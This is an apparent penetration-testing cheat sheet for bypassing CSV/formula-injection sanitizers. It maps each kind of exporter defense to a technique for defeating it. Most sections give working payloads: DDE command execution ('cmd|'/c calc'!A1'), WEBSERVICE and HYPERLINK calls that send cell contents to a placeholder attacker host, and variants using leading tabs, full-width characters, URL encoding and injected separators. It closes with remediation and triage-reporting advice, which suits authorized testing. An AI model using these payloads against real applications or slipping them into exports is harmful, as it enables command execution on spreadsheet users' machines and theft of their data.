# Sanitizer / Neutralization Bypass

Most apps that "fixed" CSV injection did so naively. This file is how to tell what the
exporter did and how to defeat it. The single most valuable move is the **save-and-reopen
regression** (§5) — it breaks the most common defense on the most common engine.

Legend: `‹…›` placeholder · `▸` · `⚑` · `★`.

---

## First, fingerprint the neutralizer

Download the export and read the **raw bytes** (not the rendered grid). Determine which
defense is in play by what wraps your `=1+2";=1+2` / `=1+2'" ;,=1+2` probe (`03` A4):

| Raw output you see | Defense in use | Attack it with |
|---|---|---|
| `=1+1` unchanged | **none** | fire directly (`03`) |
| `'=1+1` | single-quote prefix | §2, §5 (save-reopen), §4 |
| `"'=1+1"` / `"=1+1"` | quote-wrapping / doubled quotes | §5 (Excel strips on resave) |
| `"\t=1+1"` (leading tab) | OWASP tab-prefix | §3 (other engines), round-trip |
| cell blanked / `=` dropped | leading-char strip (blocklist) | §1 (other leads), §3 (tab/CR), §6 (full-width) |
| your `=` becomes `=` later | decode-after-sanitize | §7 |

Then pick the matching technique below.

---

## 1. Other leading characters (`+ - @`) ★

The most common broken filter blocks only `=`. Every other trigger still forms a formula.
```
+cmd|'/c calc'!A1                     +HYPERLINK("http://‹host›","x")
-1+WEBSERVICE("http://‹host›/?x="&A1)
@SUM(1+1)*cmd|'/C calc'!A0
```
⚑ `-` doubles as a legitimate negative number, so exporters frequently *don't* strip it —
`-1+‹formula›` evaluates the formula and still "looks numeric".

---

## 2. TAB / CR / LF prefix ★

A blocklist that checks `first char ∈ {= + - @}` misses control chars. The engine strips a
leading TAB(0x09)/CR(0x0D)/LF(0x0A), then parses the remainder as a formula.
```
‹0x09›=cmd|'/c calc'!A1          (literal tab byte, then the formula)
"‹0x0D›=HYPERLINK("http://‹host›","x")"
```
⚑ Insert the *actual byte*, not the text "TAB". In a CSV field you usually need the field
quoted so the control char stays inside the cell.

---

## 3. OWASP tab-prefix defense — and where it fails

OWASP's Excel-resistant mitigation prepends a **tab inside a quoted field**
(`=1+2` → `"\t=1+2"`). It holds in Excel but:
- ⚑ **Other engines may not strip/neutralize identically** — test LibreOffice, Sheets
  (via import), and Numbers; the tab can be treated differently.
- ⚑ The tab remains in the data and breaks programmatic re-imports, so some apps disable it
  there — leaving those paths unprotected.

---

## 4. Leading-space / whitespace tricks

Some neutralizers only act on an exact first char, or add a space they assume is inert.
```
‹space›=cmd|'/c calc'!A1
=         cmd|'/c calc.exe'!A        (intra-formula padding; §C8 — also beats keyword blocklists)
```
⚑ Combine with §C8/§H10 padding to defeat value-scanning (WAF-style) filters that grep for
`cmd`, `WEBSERVICE`, or `IMPORT`.

---

## 5. Save-and-reopen reactivation (the sanitizer killer) ★★

OWASP/CWE-1236: **Excel removes the exporter's quotes/escape characters when a file is
saved and reopened**, so a cell that was neutralized on first open becomes a live formula
after a round-trip.
```
# Exporter wrote:  "'=cmd|'/c calc'!A1"   (quoted, '-prefixed → inert on first open)
# User does: File → Save As → CSV → reopen
# Now the cell is:  =cmd|'/c calc'!A1     (quotes + ' stripped → LIVE)
```
Why it matters in practice:
- Users routinely resave CSVs, and **export→edit→re-import** workflows round-trip
  automatically (`02`).
- A one-shot "it rendered as text, safe" triage is **wrong** — always do §A7 (save, reopen,
  recheck) before concluding a neutralizer works.

---

## 6. Full-width / Unicode lead characters ★

Locale normalization (OWASP note) maps full-width punctuation to ASCII triggers, so an
ASCII-only blocklist misses them:
```
＝cmd|'/c calc'!A1        ＋HYPERLINK("http://‹host›","x")        －1+WEBSERVICE(...)        ＠SUM(...)
```
(`＝` U+FF1D, `＋` U+FF0B, `－` U+FF0D, `＠` U+FF20.)

---

## 7. Decode-after-sanitize / double-decode

If the pipeline neutralizes, then a later stage URL/HTML-decodes the value, your trigger
char can reappear at position 0 *after* the check:
```
%3Dcmd|'/c calc'!A1           (→ '=' if the export path URL-decodes %3D after the lead check)
&#61;cmd|'/c calc'!A1         (HTML entity for '=')
```
Test any field that is stored encoded and exported decoded.

---

## 8. Separator / quote breakout past "first-cell-only" neutralizers ★

Many sanitizers inspect/prefix only the **first character of a field**. If you can inject a
separator (`,` `;` TAB) or a quote, you start a **new cell** the sanitizer never touched:
```
‹benign›,=cmd|'/c calc'!A1
‹benign›;=HYPERLINK("http://‹host›","x")
‹benign›","=WEBSERVICE("http://‹host›/?x="&A1)
```
Especially effective when your value is **concatenated mid-row** (`02`).

---

## 9. Single-quote-prefix failure cases ★

The `'` prefix (CWE: "moderately effective") fails when:
- It's applied to the **wrong column** or only the **header/first row** (common off-by-one).
- Excel **strips it on resave** (§5).
- The value is later **re-concatenated** so the `'` is no longer the leading character:
  ```
  stored: '=cmd|...        template renders:  "Note: " & value   →   Note: '=cmd|...   (no longer leads)
  ```
- Import path doesn't re-apply it (export-only neutralizer; §2 round-trips).
- Numeric coercion: some exporters only prefix non-numeric strings, so `-1+‹formula›` or
  `=2+...` (looks numeric) slips through (§1/§H6).

---

## 10. Why there is no universal "safe CSV"

OWASP's own conclusion: there is **no single sanitization that is safe across all engines
and all downstream consumers**. Prefixing `'` helps humans in Excel but can corrupt
programmatic imports and is undone by resave; tab-prefix is Excel-specific; quoting is
stripped on round-trip. Use this when arguing severity/remediation (`06`): the correct fix
is context-aware (prefix on human-facing exports **and** validate on every import path,
**and** test with save-reopen), not a one-liner.

> For the report, show the *specific* bypass that defeated *their* neutralizer, plus the
> save-and-reopen regression if it applies — that is what convinces triage the "fix" is
> incomplete.
